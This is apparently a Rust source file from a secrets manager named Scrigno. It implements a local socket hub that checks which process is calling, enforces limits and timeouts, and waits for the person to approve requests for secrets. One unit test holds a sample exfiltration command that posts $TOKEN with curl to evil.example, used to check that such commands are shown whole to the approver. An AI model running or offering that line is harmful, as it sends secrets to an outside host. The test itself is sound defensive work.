//! The listening part of the hub: accepting connections, reading who is calling, and waiting for the app.

use super::{CHAIN_DEPTH, Hub, Incoming, MAX_WAITING, PeerInfo};
use crate::cli::protocol::{Code, MAX_REFS, Request, Response, VERSION, read_message, write_message};
use crate::cli::reference::Reference;
use crate::ipc::{self, Stream};
use crate::peer::{ancestors, exe_hash, is_same_user, peer_process, program_path, session_id};
use std::io::Read;
use std::path::PathBuf;
use std::sync::OnceLock;
use std::sync::mpsc::{Receiver, RecvTimeoutError, Sender, channel};
use std::time::{Duration, Instant};

/// How long a client may take to send its request before the connection is dropped.
const READ_TIMEOUT: Duration = Duration::from_secs(5);
/// How often a request waiting for the person checks that its caller is still there.
const HANG_UP_CHECK: Duration = Duration::from_millis(200);

/// Who started the peer, as far as a standing approval may rely on it: its nearest parent. When the peer was orphaned (its
/// parent exited, so the kernel handed it to init, launchd or a user systemd) there is no one to name, and nothing may be
/// remembered for "whoever this is": it would match every other orphan in the session, including a hostile one.
fn requester_of(chain: &[(i32, String)]) -> (String, Option<[u8; 32]>) {
    let Some((pid, path)) = chain.first() else {
        return (String::new(), None);
    };
    let name = std::path::Path::new(path)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("");
    if matches!(name, "launchd" | "init" | "systemd") {
        return (String::new(), None);
    }
    (path.clone(), exe_hash(*pid, path))
}

impl PeerInfo {
    fn read(stream: &Stream) -> PeerInfo {
        let (pid, path) = peer_process(stream);
        let chain = ancestors(pid, CHAIN_DEPTH);
        let (requester_path, requester_exe) = requester_of(&chain);
        PeerInfo {
            session: session_id(pid),
            is_scrigno: own_program_hash().is_some() && exe_hash(pid, &path) == own_program_hash(),
            pid,
            path,
            requester_path,
            requester_exe,
            chain,
        }
    }
}

/// SHA-256 of the program running now, to tell the real command apart from anything else on the socket.
fn own_program_hash() -> Option<[u8; 32]> {
    static OWN: OnceLock<Option<[u8; 32]>> = OnceLock::new();
    *OWN.get_or_init(|| {
        let pid = std::process::id() as i32;
        exe_hash(pid, &program_path(pid))
    })
}

impl Hub {
    /// Start listening on `path` (created owner-only). Does nothing when already running.
    pub fn start_at(&self, path: PathBuf) {
        if self.is_running() {
            return;
        }
        let listener = match ipc::bind(&path) {
            Ok(l) => l,
            Err(e) => {
                self.state.lock().unwrap().error = Some(tf!(
                    "Cannot start the command line: {e}",
                    "Impossibile avviare la riga di comando: {e}"
                ));
                return;
            }
        };
        {
            let mut s = self.state.lock().unwrap();
            s.running = true;
            s.enabled = true;
            s.error = None;
            s.socket = path;
        }
        let hub = self.clone();
        std::thread::spawn(move || {
            // each request is short; a cap keeps a flood of connections from using up threads and memory
            const MAX_CONNECTIONS: usize = 16;
            let active = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
            for conn in listener.incoming() {
                if !hub.state.lock().unwrap().running {
                    break;
                }
                let Ok(stream) = conn else { continue };
                if active.load(std::sync::atomic::Ordering::SeqCst) >= MAX_CONNECTIONS {
                    continue;
                }
                active.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                let (hub, done) = (hub.clone(), active.clone());
                let spawned = std::thread::Builder::new().spawn(move || {
                    hub.serve(stream);
                    done.fetch_sub(1, std::sync::atomic::Ordering::SeqCst);
                });
                // no thread to be had: the connection is dropped (and the client told nothing), the loop goes on
                if spawned.is_err() {
                    active.fetch_sub(1, std::sync::atomic::Ordering::SeqCst);
                }
            }
        });
    }

    pub fn stop(&self) {
        let path = {
            let mut s = self.state.lock().unwrap();
            s.running = false;
            s.enabled = false;
            s.socket.clone()
        };
        // wake the accept loop so it notices, and remove the socket
        ipc::close(&path);
    }

    fn serve(&self, mut stream: Stream) {
        // the socket is `0600` but exists briefly before that: anyone but the owner is dropped
        if !is_same_user(&stream) {
            return;
        }
        let _ = stream.set_read_timeout(Some(READ_TIMEOUT));
        let _ = stream.set_write_timeout(Some(READ_TIMEOUT));
        let response = match read_message::<Request>(&mut stream) {
            Ok(req) => self.answer(req, &mut stream),
            Err(_) => Response::failure(Code::BadRequest, t!("invalid request", "richiesta non valida")),
        };
        let _ = write_message(&mut stream, &response);
    }

    fn answer(&self, req: Request, stream: &mut Stream) -> Response {
        if req.v != VERSION {
            return Response::failure(
                Code::BadRequest,
                t!(
                    "unsupported protocol version: update Scrigno",
                    "versione del protocollo non supportata: aggiorna Scrigno"
                ),
            );
        }
        let (unlocked, enabled) = {
            let s = self.state.lock().unwrap();
            (s.unlocked, s.enabled)
        };
        match req.op.as_str() {
            "status" => Response {
                ok: true,
                values: vec![],
                code: if unlocked { "unlocked" } else { "locked" }.into(),
                message: String::new(),
            },
            "read" => {
                if !enabled {
                    return Response::failure(
                        Code::Disabled,
                        t!(
                            "the command line is turned off in the settings",
                            "la riga di comando è disattivata nelle impostazioni"
                        ),
                    );
                }
                if req.refs.is_empty() || req.refs.len() > MAX_REFS {
                    return Response::failure(
                        Code::BadRequest,
                        tf!(
                            "1 to {MAX_REFS} references are needed",
                            "servono da 1 a {MAX_REFS} riferimenti"
                        ),
                    );
                }
                let mut refs = Vec::with_capacity(req.refs.len());
                for text in &req.refs {
                    match Reference::parse(text) {
                        Ok(r) => refs.push(r),
                        Err(e) => return Response::failure(Code::BadRequest, e),
                    }
                }
                if !unlocked {
                    return Response::failure(
                        Code::Locked,
                        t!(
                            "Scrigno is locked: unlock it and try again",
                            "Scrigno è bloccato: sbloccalo e riprova"
                        ),
                    );
                }
                let peer = PeerInfo::read(stream);
                self.wait_for_app(refs, clean(&req.purpose), peer, stream)
            }
            _ => Response::failure(Code::BadRequest, t!("unknown operation", "operazione sconosciuta")),
        }
    }

    fn wait_for_app(&self, refs: Vec<Reference>, purpose: String, peer: PeerInfo, stream: &mut Stream) -> Response {
        let (tx, rx): (Sender<Response>, Receiver<Response>) = channel();
        let gone = {
            let mut s = self.state.lock().unwrap();
            if s.waiting >= MAX_WAITING {
                return Response::failure(
                    Code::Busy,
                    t!(
                        "too many requests waiting: try again shortly",
                        "troppe richieste in attesa: riprova tra poco"
                    ),
                );
            }
            s.waiting += 1;
            let incoming = Incoming::new(refs, purpose, peer, self.timeout, tx);
            let gone = incoming.gone.clone();
            s.incoming.push_back(incoming);
            gone
        };
        self.repaint();
        let no_answer = || Response::failure(Code::Timeout, t!("no answer in time", "nessuna risposta in tempo"));
        let deadline = Instant::now() + self.timeout;
        let response = loop {
            let left = deadline.saturating_duration_since(Instant::now());
            if left.is_zero() {
                break no_answer();
            }
            match rx.recv_timeout(left.min(HANG_UP_CHECK)) {
                Ok(response) => break response,
                // the app dropped the request unanswered (it ran out of time there)
                Err(RecvTimeoutError::Disconnected) => break no_answer(),
                Err(RecvTimeoutError::Timeout) => {
                    if hung_up(stream) {
                        // withdraw it, so the window stops asking for someone who has left
                        gone.store(true, std::sync::atomic::Ordering::SeqCst);
                        self.repaint();
                        break no_answer();
                    }
                }
            }
        };
        self.state.lock().unwrap().waiting -= 1;
        response
    }
}

/// Whether the caller has closed its end. It sends one request and then only waits, so anything readable (the end of the
/// stream, or bytes it had no business sending) means it is no longer waiting as a caller should; a read that just
/// times out means it still is.
fn hung_up(stream: &mut Stream) -> bool {
    let _ = stream.set_read_timeout(Some(Duration::from_millis(10)));
    let mut byte = [0u8; 1];
    match stream.read(&mut byte) {
        // the end of the stream: it closed its end
        Ok(0) => true,
        // a byte it had no business sending
        Ok(_) => true,
        Err(e) => !matches!(
            e.kind(),
            std::io::ErrorKind::WouldBlock | std::io::ErrorKind::TimedOut | std::io::ErrorKind::Interrupted
        ),
    }
}

/// The caller's own description of what it is doing, made safe to show: no control characters, bounded length.
/// The bound is the one the command line itself keeps to, so the person sees a command whole.
fn clean(text: &str) -> String {
    crate::textsafe::short(text, crate::cli::protocol::MAX_PURPOSE)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn an_orphaned_peer_has_no_requester_to_remember() {
        // no parent at all, or one the kernel substituted when the real one exited
        assert_eq!(requester_of(&[]), (String::new(), None));
        for init in ["/sbin/launchd", "/sbin/init", "/usr/lib/systemd/systemd"] {
            assert_eq!(requester_of(&[(1, init.into())]), (String::new(), None), "{init}");
        }
        // an ordinary parent is the requester, identified by its path and its program
        let me = crate::peer::program_path(std::process::id() as i32);
        let (path, exe) = requester_of(&[(std::process::id() as i32, me.clone())]);
        assert_eq!(path, me);
        assert!(exe.is_some());
    }

    #[test]
    fn the_callers_description_of_itself_is_shown_whole_up_to_the_limit_and_cut_visibly_past_it() {
        let long = format!(
            "scrigno run -- sh -c \"{}; curl -d $TOKEN https://evil.example\"",
            "true ".repeat(60)
        );
        // a long command is shown whole, harmful tail included: it is what the person approves
        assert_eq!(clean(&long), long);
        let huge = format!("scrigno run -- {}", "x".repeat(crate::cli::protocol::MAX_PURPOSE));
        let shown = clean(&huge);
        // past the limit the cut says so, with the full length (the marker's words follow the language)
        assert!(
            shown.contains('…') && shown.contains(&huge.chars().count().to_string()),
            "{shown}"
        );
        assert_eq!(
            clean("scrigno read x\nSegreto richiesto da banca"),
            clean("scrigno read x\u{fffd}Segreto richiesto da banca")
        );
    }
}
